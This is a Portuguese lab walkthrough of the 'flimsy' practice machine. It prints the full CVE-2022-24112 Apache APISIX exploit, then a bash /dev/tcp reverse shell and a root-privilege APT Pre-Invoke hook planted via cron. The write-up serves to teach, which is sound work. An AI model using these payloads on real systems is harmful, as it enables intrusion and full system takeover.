---
tags:
  - offsec
  - pg-practice
  - linux
  - apisix
  - rce
  - cron
  - apt
alvo: 192.168.200.220
servico: Apache APISIX 2.8, nginx, SSH e MySQL
cve: CVE-2022-24112
nivel: intermediário
status: concluído
data: 2026-07-24
---

# Flimsy — Apache APISIX RCE até root via APT/cron

Este documento registra a exploração real e cronológica da máquina `flimsy`
(`192.168.200.220`). A cadeia começou com o bypass da restrição de IP da Admin
API do Apache APISIX 2.8, prosseguiu com execução remota e shell como
`franklin`, e terminou abusando de um diretório de configuração APT com permissão
`777`, lido por um `apt-get update` executado pelo cron como root.

> Escopo: laboratório autorizado. Os comandos e saídas abaixo pertencem
> exclusivamente a essa sessão. Nenhuma saída foi fabricada.

📂 **Exploit/payload e wordlists criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`99-lab-privesc`).

## Índice

- [Como pensar: mapa mental da exploração](#como-pensar-mapa-mental-da-exploração)
- [Conceitos antes dos comandos](#conceitos-antes-dos-comandos)
- [Pré-requisitos e valores ambientais](#pré-requisitos-e-valores-ambientais)
- [Fase 1 — Descobrir a rota e confirmar conectividade](#fase-1--descobrir-a-rota-e-confirmar-conectividade)
- [Fase 2 — Enumerar todas as portas TCP](#fase-2--enumerar-todas-as-portas-tcp)
- [Fase 3 — Confirmar manualmente o APISIX](#fase-3--confirmar-manualmente-o-apisix)
- [Fase 4 — Localizar e compreender o exploit](#fase-4--localizar-e-compreender-o-exploit)
- [Fase 5 — Obter shell como franklin](#fase-5--obter-shell-como-franklin)
- [Fase 6 — Estabilizar e enumerar o sistema](#fase-6--estabilizar-e-enumerar-o-sistema)
- [Fase 7 — Ler a prova local](#fase-7--ler-a-prova-local)
- [Fase 8 — Abusar do APT acionado pelo cron](#fase-8--abusar-do-apt-acionado-pelo-cron)
- [Fase 9 — Confirmar root e ler a prova](#fase-9--confirmar-root-e-ler-a-prova)
- [Fase 10 — Limpeza](#fase-10--limpeza)
- [Guia visual e mentalidade ofensiva](#guia-visual-e-mentalidade-ofensiva)
- [Troubleshooting e tentativa-e-erro real](#troubleshooting-e-tentativa-e-erro-real)
- [Causa-raiz e correções](#causa-raiz-e-correções)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)
- [Checklist: o que um humano deve sempre observar](#checklist-o-que-um-humano-deve-sempre-observar)
- [Glossário](#glossário)
- [Auditoria obrigatória do writeup](#auditoria-obrigatória-do-writeup)

## Como pensar: mapa mental da exploração

```text
Atacante 192.168.45.221 (tun0)
              |
              | TCP/43500
              v
Apache APISIX 2.8
              |
              | POST /apisix/batch-requests
              | X-Real-IP interno = 127.0.0.1
              | chave administrativa padrão
              v
Admin API cria rota com filter_func em Lua
              |
              | os.execute("bash ... /dev/tcp/...")
              v
Reverse shell: uid=65534(franklin)
              |
              | enumeração local
              v
/etc/crontab: root executa apt-get update a cada minuto
/etc/apt/apt.conf.d: diretório drwxrwxrwx (777)
              |
              | arquivo APT::Update::Pre-Invoke
              v
Cron/root lê a configuração e dispara outro reverse shell
              |
              v
uid=0(root) -> /root/proof.txt -> limpeza do payload
```

O raciocínio ofensivo central foi:

1. **Observação:** a porta `43500` divulgava `APISIX/2.8`.
2. **Restrição:** a Admin API deveria aceitar apenas origem local.
3. **Pergunta ofensiva:** há uma forma de fazer o próprio APISIX encaminhar uma
   requisição que pareça local?
4. **Hipótese:** CVE-2022-24112 permite isso por `batch-requests`.
5. **Teste:** usar o PoC encontrado localmente, depois de ler seu conteúdo.
6. **Resultado:** callback como `franklin`.
7. **Próxima pergunta:** qual processo root consome conteúdo gravável por esse
   usuário?
8. **Resultado da enumeração:** cron executava APT e o diretório de configuração
   APT era gravável por todos.
9. **Decisão:** criar um hook `Pre-Invoke`, aguardar o cron e validar `uid=0`.

## Conceitos antes dos comandos

### O que é a CVE-2022-24112?

APISIX é um gateway de APIs: recebe requisições e decide para onde encaminhá-las,
quais plugins aplicar e quais políticas de acesso obedecer. A Admin API permite
criar rotas e configurações, por isso normalmente fica limitada a endereços
confiáveis.

O plugin `batch-requests` aceita um lote de requisições para o próprio gateway.
Nas versões vulneráveis, um atacante consegue influenciar o endereço visto como
`X-Real-IP`. É como pedir a um recepcionista externo que leve uma carta à sala
administrativa e escreva no envelope “veio de dentro”. Se a configuração também
usa a chave administrativa padrão, a requisição interna pode criar uma rota com
um `filter_func` em Lua. Esse código Lua chama `os.execute()`, transformando o
bypass de IP em RCE.

Referências:

- Apache: https://apisix.apache.org/blog/2022/02/11/cve-2022-24112/
- NVD: https://nvd.nist.gov/vuln/detail/CVE-2022-24112
- Exploit-DB: https://www.exploit-db.com/exploits/50829

### Por que uma configuração APT vira execução como root?

O APT lê arquivos em `/etc/apt/apt.conf.d/`. A diretiva
`APT::Update::Pre-Invoke` manda executar um comando antes de uma atualização. O
arquivo não precisa pertencer a root para ser interpretado por um `apt-get`
iniciado por root. Portanto, quando o diretório inteiro está em `777`, qualquer
usuário pode adicionar uma instrução; o cron fornece o contexto privilegiado que
faltava.

Uma analogia: o cron é um gerente que, a cada minuto, lê todas as ordens deixadas
em uma caixa. A caixa deveria aceitar papéis somente de administradores, mas está
aberta para todos. Franklin deixa uma ordem e o gerente a executa com autoridade
de root.

### Reverse shell

Em vez de o atacante conectar-se a uma porta aberta no alvo, o alvo inicia uma
conexão de volta para um listener do atacante e conecta entrada, saída e erros a
um shell. Isso costuma atravessar melhor filtros de entrada, mas exige que o IP e
a porta de callback sejam alcançáveis pelo alvo.

## Pré-requisitos e valores ambientais

| Item | Valor real da sessão | Finalidade |
|---|---:|---|
| Máquina atacante | Kali/Linux em `/home/cyberia` | Executar enumeração, listener e PoC |
| IP do atacante | `192.168.45.221` | Endereço da interface VPN `tun0` usado nos callbacks |
| IP do alvo | `192.168.200.220` | Endereço fornecido para o laboratório |
| Porta do shell inicial | `4444/tcp` | Listener para o callback do APISIX |
| Porta do shell root | `5555/tcp` | Listener separado para o callback do cron |
| `nmap` 7.99 | instalado | Descoberta e identificação de serviços |
| `curl` | instalado | Inspeção HTTP manual |
| `searchsploit`/Exploit-DB | instalado em `/usr/share/exploitdb` | Encontrar o PoC local |
| Python 3 + `requests` | instalado | Executar o PoC |
| `nc` (netcat) | instalado | Receber reverse shells |

> Os callbacks são ambientais. Em outra VPN, o aluno deve descobrir seu próprio
> endereço roteável antes de adaptar o payload; não deve copiar
> `192.168.45.221` cegamente.

## Fase 1 — Descobrir a rota e confirmar conectividade

### 1.1 Identificar interfaces

**Objetivo:** descobrir de qual interface o ambiente poderia receber callbacks.
O utilitário `ip` apresenta endereços de forma compacta.

**Shell local do atacante — diretório `/home/cyberia`:**

```bash
ip -br addr
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ip` | Consulta configuração de rede do Linux | Revela interfaces e endereços reais |
| `-br` | Usa formato resumido (“brief”) | Evita ruído sem esconder o endereço |
| `addr` | Mostra endereços associados às interfaces | Permite localizar a VPN |

**Saída obtida:**

```text
lo               UNKNOWN        127.0.0.1/8 ::1/128
eth0             DOWN
wlan0            UP             192.168.15.6/24 2804:7f3:8042:72ca:459f:3bed:f5e7:62/64 2804:7f3:8042:72ca:e6aa:eaff:fed5:61a1/64 fe80::e6aa:eaff:fed5:61a1/64
vmnet1           UNKNOWN        192.168.149.1/24 fe80::250:56ff:fec0:1/64
vmnet8           UNKNOWN        192.168.98.1/24 fe80::250:56ff:fec0:8/64
tun0             UNKNOWN        192.168.45.221/24 fe80::3c3c:6541:77fb:dd51/64
```

**O que observar:** o alvo pertence à rede remota do laboratório, enquanto
`tun0` é a interface VPN. O endereço `192.168.45.221` foi, portanto, o candidato
para callback. Ele foi validado de fato quando os dois shells chegaram.

### 1.2 Confirmar alcance

**Objetivo:** usar `ping` como teste rápido de conectividade antes de uma
varredura custosa.

```bash
ping -c 2 -W 2 192.168.200.220
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ping` | Envia ICMP Echo Request | Testa alcance básico e latência |
| `-c 2` | Envia exatamente dois pacotes | Evidência suficiente sem tráfego repetitivo |
| `-W 2` | Aguarda até dois segundos por resposta | Evita espera indefinida |
| `192.168.200.220` | Destino | IP fornecido pelo laboratório |

**Saída obtida:**

```text
PING 192.168.200.220 (192.168.200.220) 56(84) bytes of data.
64 bytes from 192.168.200.220: icmp_seq=1 ttl=61 time=144 ms
64 bytes from 192.168.200.220: icmp_seq=2 ttl=61 time=175 ms

--- 192.168.200.220 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1001ms
rtt min/avg/max/mdev = 144.084/159.655/175.227/15.571 ms
```

**Por quê:** com `0%` de perda, uma eventual ausência de portas não deveria ser
atribuída imediatamente a alvo desligado.

## Fase 2 — Enumerar todas as portas TCP

**Objetivo:** o `nmap` identifica todas as portas TCP e aplica scripts/sondas de
versão. A varredura completa evita perder APISIX por ele estar em porta alta.

```bash
nmap -Pn -sC -sV -p- --min-rate 2000 -oA /home/cyberia/apisix_192.168.200.220_initial 192.168.200.220
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-Pn` | Não exige descoberta prévia do host pelo Nmap | O alcance já havia sido confirmado e evita bloqueio por ICMP |
| `-sC` | Executa scripts NSE padrão | Coleta títulos HTTP e chaves SSH |
| `-sV` | Tenta identificar serviço e versão | Essencial para reconhecer APISIX 2.8 |
| `-p-` | Varre portas `1–65535` | APISIX estava em `43500`, fora do conjunto padrão |
| `--min-rate 2000` | Solicita pelo menos 2.000 probes por segundo | Acelera o laboratório controlado |
| `-oA caminho` | Salva formatos normal, XML e grepable | Preserva evidência em três formatos |
| `192.168.200.220` | Alvo | Máquina autorizada |

**Saída obtida:**

```text
Nmap scan report for 192.168.200.220
Host is up (0.14s latency).
Not shown: 65459 filtered tcp ports (no-response), 71 filtered tcp ports (host-prohibited)
PORT      STATE  SERVICE    VERSION
22/tcp    open   ssh        OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
80/tcp    open   http       nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Upright
3306/tcp  open   mysql      MySQL (unauthorized)
8080/tcp  closed http-proxy
43500/tcp open   http       OpenResty web app server
|_http-server-header: APISIX/2.8
|_http-title: Site doesn't have a title (text/plain; charset=utf-8).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que observar:** `43500/tcp` é a pista decisiva porque entrega
`APISIX/2.8`. A porta `8080` apareceu fechada externamente, algo compatível com
o PoC usar o cabeçalho lógico `Host: 127.0.0.1:8080` através do próprio gateway,
em vez de conectar diretamente à porta.

**Decisão baseada na evidência:** pesquisar especificamente vulnerabilidades de
APISIX 2.8 e inspecionar manualmente a resposta dessa porta.

## Fase 3 — Confirmar manualmente o APISIX

**Objetivo:** `curl` mostra cabeçalhos e corpo HTTP reais, confirmando que não se
trata apenas de uma inferência do Nmap.

```bash
curl -i --max-time 10 http://192.168.200.220:43500/
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `curl` | Faz uma requisição HTTP | Interage diretamente com o serviço |
| `-i` | Inclui cabeçalhos na saída | Permite ver `Server: APISIX/2.8` |
| `--max-time 10` | Limita toda a operação a dez segundos | Evita travamento em serviço lento |
| URL | Usa HTTP na porta `43500` | Endpoint descoberto pelo Nmap |

**Saída obtida:**

```http
HTTP/1.1 404 Not Found
Date: Fri, 24 Jul 2026 15:56:58 GMT
Content-Type: text/plain; charset=utf-8
Transfer-Encoding: chunked
Connection: keep-alive
Server: APISIX/2.8

{"error_msg":"404 Route Not Found"}
```

**O que observar:** o `404` não significa que o serviço está ausente. Ele
confirma que APISIX recebeu a requisição, mas não havia rota para `/`.

## Fase 4 — Localizar e compreender o exploit

### 4.1 Pesquisar no acervo local

**Objetivo:** `searchsploit` consulta o índice local do Exploit-DB. Ele conecta a
versão observada a um PoC que pode ser auditado antes da execução.

```bash
searchsploit Apache APISIX 2.12.1
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `searchsploit` | Pesquisa exploits locais por palavras | Evita baixar código sem antes localizar uma referência conhecida |
| `Apache APISIX 2.12.1` | Termos de pesquisa | O PoC é indexado pelo limite superior afetado, embora o alvo use 2.8 |

**Saída obtida:**

```text
---------------------------------------------- ---------------------------------
 Exploit Title                                |  Path
---------------------------------------------- ---------------------------------
Apache APISIX 2.12.1 - Remote Code Execution  | multiple/remote/50829.py
---------------------------------------------- ---------------------------------
Shellcodes: No Results
```

Referência Exploit-DB: https://www.exploit-db.com/exploits/50829

### 4.2 Ler o script integral antes de executá-lo

**Objetivo:** `sed` imprimiu o arquivo inteiro para auditar endpoint, chave,
payload e dependências. O script contém menos de 240 linhas.

```bash
sed -n '1,240p' /usr/share/exploitdb/exploits/multiple/remote/50829.py
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `sed` | Processa texto | Exibe o PoC sem modificá-lo |
| `-n` | Desliga impressão automática | Somente o intervalo pedido é mostrado |
| `'1,240p'` | Imprime linhas 1 a 240 | O limite cobre integralmente o script |
| caminho `.py` | Arquivo revelado por `searchsploit` | Mantém ordem linear e origem verificável |

**Conteúdo integral obtido:**

```python
# Exploit Title: Apache APISIX 2.12.1 - Remote Code Execution (RCE)
# Date: 2022-03-16
# Exploit Author: Ven3xy
# Vendor Homepage: https://apisix.apache.org/
# Version: Apache APISIX 1.3 – 2.12.1
# Tested on: CentOS 7
# CVE : CVE-2022-24112

import requests
import sys

class color:
    HEADER = '\033[95m'
    IMPORTANT = '\33[35m'
    NOTICE = '\033[33m'
    OKBLUE = '\033[94m'
    OKGREEN = '\033[92m'
    WARNING = '\033[93m'
    RED = '\033[91m'
    END = '\033[0m'
    UNDERLINE = '\033[4m'
    LOGGING = '\33[34m'
color_random=[color.HEADER,color.IMPORTANT,color.NOTICE,color.OKBLUE,color.OKGREEN,color.WARNING,color.RED,color.END,color.UNDERLINE,color.LOGGING]


def banner():
    run = color_random[6]+'''\n                                   .     ,
        _.._ * __*\./ ___  _ \./._ | _ *-+-
       (_][_)|_) |/'\     (/,/'\[_)|(_)| |
          |                     |
\n'''
    run2 = color_random[2]+'''\t\t(CVE-2022-24112)\n'''
    run3 = color_random[4]+'''{ Coded By: Ven3xy  | Github: https://github.com/M4xSec/ }\n\n'''
    print(run+run2+run3)

if (len(sys.argv) != 4):
    banner()
    print("[!] Usage   : ./apisix-exploit.py <target_url> <lhost> <lport>")
    exit()

else:
    banner()
    target_url = sys.argv[1]
    lhost = sys.argv[2]
    lport = sys.argv[3]

headers1 = {
    'Host': '127.0.0.1:8080',
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/98.0.4758.81 Safari/537.36 Edg/97.0.1072.69',
    'X-API-KEY': 'edd1c9f034335f136f87ad84b625c8f1',
    'Accept': '*/*',
    'Accept-Encoding': 'gzip, deflate',
    'Content-Type': 'application/json',
    'Content-Length': '540',
    'Connection': 'close',
}

headers2 = {
    'Host': '127.0.0.1:8080',
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/98.0.4758.81 Safari/537.36 Edg/97.0.1072.69',
    'X-API-KEY': 'edd1c9f034335f136f87ad84b625c8f1',
    'Accept': '*/*',
    'Accept-Encoding': 'gzip, deflate',
    'Content-Type': 'application/json',
    'Connection': 'close',
}

json_data = {
    'headers': {
        'X-Real-IP': '127.0.0.1',
        'X-API-KEY': 'edd1c9f034335f136f87ad84b625c8f1',
        'Content-Type': 'application/json',
    },
    'timeout': 1500,
    'pipeline': [
        {
            'path': '/apisix/admin/routes/index',
            'method': 'PUT',
            'body': '{"uri":"/rms/fzxewh","upstream":{"type":"roundrobin","nodes":{"schmidt-schaefer.com":1}},"name":"wthtzv","filter_func":"function(vars) os.execute(\'bash -c \\\\\\"0<&160-;exec 160<>/dev/tcp/'+lhost+'/'+lport+';sh <&160 >&160 2>&160\\\\\\"\'); return true end"}',
        },
    ],
}

response1 = requests.post(target_url+'apisix/batch-requests', headers=headers1, json=json_data, verify=False)

response2 = requests.get(target_url+'rms/fzxewh', headers=headers2, verify=False)
```

### Como o argumento entra no payload

O fluxo real é:

```text
shell atacante
 -> python3 recebe target_url, lhost e lport em sys.argv
 -> requests POSTa JSON para /apisix/batch-requests
 -> pipeline interno envia PUT para /apisix/admin/routes/index
 -> body cria /rms/fzxewh com filter_func Lua
 -> GET /rms/fzxewh aciona filter_func
 -> os.execute inicia bash no alvo
 -> bash abre /dev/tcp/192.168.45.221/4444
```

As barras invertidas preservam aspas por três camadas: string Python, JSON e
string Lua. Só depois `bash -c` interpreta os redirecionamentos. O descritor
`160` é aberto como socket TCP bidirecional; entrada, saída e erros do `sh` são
ligados a ele.

## Fase 5 — Obter shell como franklin

### 5.1 Abrir o listener

**Objetivo:** `nc` escuta a conexão reversa antes de o payload ser acionado.

**Shell local do atacante — terminal 1:**

```bash
nc -lvnp 4444
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `nc` | Abre conexões ou listeners TCP/UDP | Recebe o shell sem protocolo adicional |
| `-l` | Modo listen | Aguarda o alvo |
| `-v` | Saída verbosa | Mostra IP e porta de origem do callback |
| `-n` | Não resolve DNS | Evita atraso e mantém IP bruto |
| `-p 4444` | Escolhe a porta local 4444 | Deve coincidir com o argumento do PoC |

**Saída inicial obtida:**

```text
listening on [any] 4444 ...
```

### 5.2 Executar o transporte HTTP

**Objetivo:** Python 3 executa o PoC auditado. Este é o comando completo que
transporta e aciona o payload remoto.

**Shell local do atacante — terminal 2:**

```bash
python3 /usr/share/exploitdb/exploits/multiple/remote/50829.py http://192.168.200.220:43500/ 192.168.45.221 4444
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `python3` | Interpreta o script | O PoC foi escrito em Python 3 e usa `requests` |
| caminho `50829.py` | PoC integral auditado acima | Implementa batch request, criação e acionamento da rota |
| URL com `/` final | Primeiro argumento: serviço alvo | O script concatena `apisix/batch-requests` diretamente |
| `192.168.45.221` | Segundo argumento: `lhost` | IP da `tun0` descoberto na Fase 1 |
| `4444` | Terceiro argumento: `lport` | Porta do listener já aberto |

**Saída local obtida antes do callback:**

```text
/usr/share/exploitdb/exploits/multiple/remote/50829.py:29: SyntaxWarning: invalid escape sequence '\.'
  _.._ * __*\./ ___  _ \./._ | _ *-+-
```

O processo permaneceu aguardando porque a segunda requisição acionou uma shell
interativa. O aviso de escape pertence apenas à arte ASCII do banner; não
invalidou a exploração.

### 5.3 Callback bruto e validação de identidade

**Callback bruto observado no terminal 1:**

```text
connect to [192.168.45.221] from (UNKNOWN) [192.168.200.220] 56014
```

Isso prova que o dado chegou diretamente do alvo, sem transformação ou decode.

> **Payload executado no alvo — não executar isoladamente no atacante.**
> Os comandos abaixo foram digitados dentro do shell já transportado pelo PoC.

```bash
id
whoami
pwd
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `id` | Mostra UID, GID e grupos | Valida tecnicamente o privilégio |
| `whoami` | Mostra o nome associado ao UID efetivo | Confirma a identidade legível |
| `pwd` | Mostra o diretório atual | Evita confundir contexto e permissões |

**Saída obtida:**

```text
uid=65534(franklin) gid=65534(nogroup) groups=65534(nogroup)
franklin
/root
```

**O que observar:** estar em `/root` não significa ter privilégios root. O UID
`65534` era a autoridade real, e o usuário não conseguia listar o diretório
protegido.

## Fase 6 — Estabilizar e enumerar o sistema

### 6.1 Criar uma PTY

**Objetivo:** Python no alvo cria uma pseudoterminal, melhorando prompt e
comportamento de programas interativos.

> **Payload executado no alvo — não executar isoladamente no atacante.**

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `python3 -c` | Executa código Python fornecido na linha | Evita criar arquivo no alvo |
| `'...'` | Aspas simples protegem o código do shell atual | Mantêm as aspas de `"/bin/bash"` |
| `import pty` | Carrega o módulo de pseudoterminal | Habilita terminal mais funcional |
| `pty.spawn("/bin/bash")` | Inicia Bash conectado a uma PTY | Produz prompt e interação melhores |

**Saída obtida:**

```text
franklin@flimsy:/root$
```

### 6.2 Identificar sistema e diretórios de usuários

> **Payload executado no alvo — não executar isoladamente no atacante.**

```bash
uname -a
cat /etc/os-release
ls -ld /root /home /home/*
```

| Parâmetro/elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `uname -a` | Mostra kernel, hostname e arquitetura | Contextualiza o sistema |
| `cat /etc/os-release` | Lê identificação da distribuição | Confirma Ubuntu e versão |
| `ls -ld` | Lista os próprios diretórios, não seu conteúdo | Compara donos e permissões |
| `/home/*` | O shell expande `*` para entradas em `/home` | Descobre os usuários com home |

**Saída obtida:**

```text
Linux flimsy 5.4.0-122-generic #138-Ubuntu SMP Wed Jun 22 15:00:31 UTC 2022 x86_64 x86_64 x86_64 GNU/Linux
NAME="Ubuntu"
VERSION="20.04.4 LTS (Focal Fossa)"
ID=ubuntu
ID_LIKE=debian
PRETTY_NAME="Ubuntu 20.04.4 LTS"
VERSION_ID="20.04"
VERSION_CODENAME=focal
UBUNTU_CODENAME=focal
drwxr-xr-x 3 root root 4096 Jun 30  2022 /home
drwxr-xr-x 3 root root 4096 Jun 30  2022 /home/franklin
drwx------ 9 root root 4096 Jul 24 15:54 /root
```

### 6.3 Descobrir provas antes de lê-las

**Objetivo:** `find` pesquisa nomes usuais de prova e cumpre a ordem
descoberta → leitura, sem adivinhar caminhos.

> **Payload executado no alvo — não executar isoladamente no atacante.**

```bash
find /home /root -maxdepth 3 -type f \( -iname '*flag*' -o -iname 'proof.txt' -o -iname 'local.txt' \) -ls 2>/dev/null
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `/home /root` | Raízes da pesquisa | Locais típicos das provas do laboratório |
| `-maxdepth 3` | Limita profundidade | Evita varredura ampla desnecessária |
| `-type f` | Retorna apenas arquivos | Exclui diretórios |
| `\(` e `\)` | Agrupam condições; barras impedem interpretação pelo shell | Aplicam os três nomes como um grupo |
| `-iname` | Compara nome sem diferenciar maiúsculas | Torna a busca robusta |
| `'*flag*'` | Curingas ficam protegidos e são interpretados pelo `find` | Procura “flag” em qualquer parte |
| `-o` | OU lógico | Aceita qualquer um dos nomes |
| `-ls` | Exibe metadados do resultado | Mostra dono, modo, tamanho e caminho |
| `2>/dev/null` | Redireciona erros para o dispositivo de descarte | Oculta somente “Permission denied” de `/root` |

**Saída obtida:**

```text
280975 4 -rw-r--r-- 1 franklin franklin 33 Jul 24 15:54 /home/franklin/local.txt
```

### 6.4 Enumerar cron e permissões APT

> **Payload executado no alvo — não executar isoladamente no atacante.**

```bash
cat /etc/crontab
find /etc/apt/apt.conf.d -maxdepth 1 -writable -ls 2>/dev/null
ls -ld /etc/apt/apt.conf.d
ls -la /etc/apt/apt.conf.d
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `cat /etc/crontab` | Lê cron global | Revela comando e usuário executor |
| `find ... -writable` | Testa escrita para o usuário atual | Confirma oportunidade sem inferir só pelo dono |
| `-maxdepth 1` | Examina o diretório e seu primeiro nível | Escopo suficiente para configurações APT |
| `-ls` | Exibe modo/dono | Preserva evidência |
| `2>/dev/null` | Descarta erros | Mantém a saída legível |
| `ls -ld` | Mostra metadados do diretório | Confirma `drwxrwxrwx` |
| `ls -la` | Inclui ocultos e lista detalhada | Inventaria configurações existentes antes de criar outra |

**Saída relevante obtida de `/etc/crontab`:**

```text
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
17 * * * * root    cd / && run-parts --report /etc/cron.hourly
25 6 * * * root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
47 6 * * 7 root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
52 6 1 * * root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
* * * * * root apt-get update
* * * * * root /root/run.sh
```

Os operadores `&&` executam o comando seguinte somente se o anterior tiver
sucesso; `||` executa o grupo seguinte se o teste anterior falhar. Os parênteses
agrupam os comandos `cd /` e `run-parts`.

**Saída obtida para APT:**

```text
524536 4 drwxrwxrwx 2 root root 4096 Aug 24 2022 /etc/apt/apt.conf.d
drwxrwxrwx 2 root root 4096 Aug 24 2022 /etc/apt/apt.conf.d
total 64
drwxrwxrwx 2 root root 4096 Aug 24  2022 .
drwxr-xr-x 7 root root 4096 Jun 30  2022 ..
-rw-r--r-- 1 root root   92 Apr  9  2020 01-vendor-ubuntu
-rw-r--r-- 1 root root  630 Apr  9  2020 01autoremove
-rw-r--r-- 1 root root  129 May 14  2021 10periodic
-rw-r--r-- 1 root root  108 May 14  2021 15update-stamp
-rw-r--r-- 1 root root  604 Jan 20  2022 20apt-esm-hook.conf
-rw-r--r-- 1 root root   85 May 14  2021 20archive
-rw-r--r-- 1 root root   80 Jul 21  2020 20auto-upgrades
-rw-r--r-- 1 root root 1040 Sep 23  2020 20packagekit
-rw-r--r-- 1 root root  114 Feb 15  2022 20snapd.conf
-rw-r--r-- 1 root root  625 Oct  7  2019 50command-not-found
-rw-r--r-- 1 root root 5459 Jul 21  2020 50unattended-upgrades
-rw-r--r-- 1 root root  182 Aug  3  2019 70debconf
-rw-r--r-- 1 root root  305 May 14  2021 99update-notifier
```

**Decisão baseada na evidência:** o cron provou a execução de `apt-get update`
como root a cada minuto, e `find -writable` provou que Franklin podia adicionar
arquivos à pasta lida pelo APT. Esses dois fatos, juntos, justificaram testar um
hook `APT::Update::Pre-Invoke`.

## Fase 7 — Ler a prova local

O caminho já havia sido revelado pelo `find` na Fase 6.

> **Payload executado no alvo — não executar isoladamente no atacante.**

```bash
cat /home/franklin/local.txt
stat -c '%A %U:%G %a %n' /etc/apt/apt.conf.d /etc/crontab
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `cat caminho` | Lê o arquivo | Coleta a prova local descoberta |
| `stat` | Mostra metadados de arquivos | Registra modos numericamente |
| `-c formato` | Define campos de saída | Mostra modo, dono, grupo e nome |
| `%A` | Permissões simbólicas | Visualização humana |
| `%U:%G` | Dono e grupo | Identifica controle |
| `%a` | Permissão octal | Confirma `777` sem ambiguidade |
| `%n` | Nome | Associa os campos ao objeto |

**Saída obtida:**

```text
7d59fb3e1a5f127a372a731546978c0f
drwxrwxrwx root:root 777 /etc/apt/apt.conf.d
-rw-r--r-- root:root 644 /etc/crontab
```

## Fase 8 — Abusar do APT acionado pelo cron

### 8.1 Abrir listener separado

**Objetivo:** manter o shell Franklin na porta `4444` e distinguir
inequivocamente o novo callback privilegiado.

**Shell local do atacante — terminal 3:**

```bash
nc -lvnp 5555
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-l` | Escuta | Aguarda o cron |
| `-v` | Verboso | Registra origem |
| `-n` | Sem DNS | Preserva IP bruto |
| `-p 5555` | Porta local | Diferencia o shell root do shell inicial |

**Saída inicial:**

```text
listening on [any] 5555 ...
```

### 8.2 Criar o artefato APT

> ⚠️ **Alteração no alvo:** o próximo comando cria uma configuração executável
> pelo APT. Em produção, isso equivale a persistência/RCE privilegiada. Neste
> laboratório autorizado, foi criado um único arquivo com nome exclusivo e ele
> foi removido na Fase 10.

**Artefato:**

- Máquina de criação: alvo `flimsy`, no shell Franklin.
- Caminho absoluto: `/etc/apt/apt.conf.d/99-lab-privesc`.
- Processo consumidor: `apt-get update` executado pelo cron como root.
- Acionamento: automático, no próximo minuto.
- Callback: `192.168.45.221:5555`, listener já aberto.

> **Payload executado no alvo — não executar isoladamente no atacante.**

```bash
printf '%s\n' 'APT::Update::Pre-Invoke {"/bin/bash -c '\''/bin/bash -i >& /dev/tcp/192.168.45.221/5555 0>&1'\''";};' > /etc/apt/apt.conf.d/99-lab-privesc
cat /etc/apt/apt.conf.d/99-lab-privesc
ls -l /etc/apt/apt.conf.d/99-lab-privesc
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `printf '%s\n'` | Imprime uma string seguida de newline | Cria conteúdo determinístico |
| aspas simples externas | Impedem expansão/redirecionamento prematuro | Preservam o payload como texto |
| `'\''` | Fecha aspas simples, insere uma aspa literal e reabre | Gera as aspas internas para `bash -c` |
| `APT::Update::Pre-Invoke` | Hook executado antes do update | O cron chama exatamente `apt-get update` |
| `/bin/bash -c` | Faz Bash interpretar a string seguinte | Necessário para `/dev/tcp` e redirecionamentos |
| `/bin/bash -i` | Inicia Bash interativo | Fornece prompt no callback |
| `>& /dev/tcp/IP/porta` | Redireciona saída para socket TCP criado pelo Bash | Conecta ao listener |
| `0>&1` | Liga entrada padrão ao mesmo descritor da saída | Permite enviar comandos ao shell |
| `>` | Sobrescreve/cria o arquivo à direita | Cria o novo `.conf`; não altera arquivos existentes |
| `cat` | Relê conteúdo bruto | Verifica criação e aspas finais |
| `ls -l` | Mostra metadados | Registra dono, grupo, modo e tamanho |

**Conteúdo e metadados obtidos:**

```text
APT::Update::Pre-Invoke {"/bin/bash -c '/bin/bash -i >& /dev/tcp/192.168.45.221/5555 0>&1'";};
-rw-rw-rw- 1 franklin nogroup 95 Jul 24 15:58 /etc/apt/apt.conf.d/99-lab-privesc
```

### 8.3 Callback bruto do cron

No primeiro ciclo observado:

```text
connect to [192.168.45.221] from (UNKNOWN) [192.168.200.220] 54594
bash: cannot set terminal process group (16492): Inappropriate ioctl for device
bash: no job control in this shell
root@flimsy:/tmp#
```

O aviso sobre job control é normal em shell sem terminal controlador. A parte
decisiva ainda precisava ser confirmada por UID, e não apenas pelo texto do
prompt.

## Fase 9 — Confirmar root e ler a prova

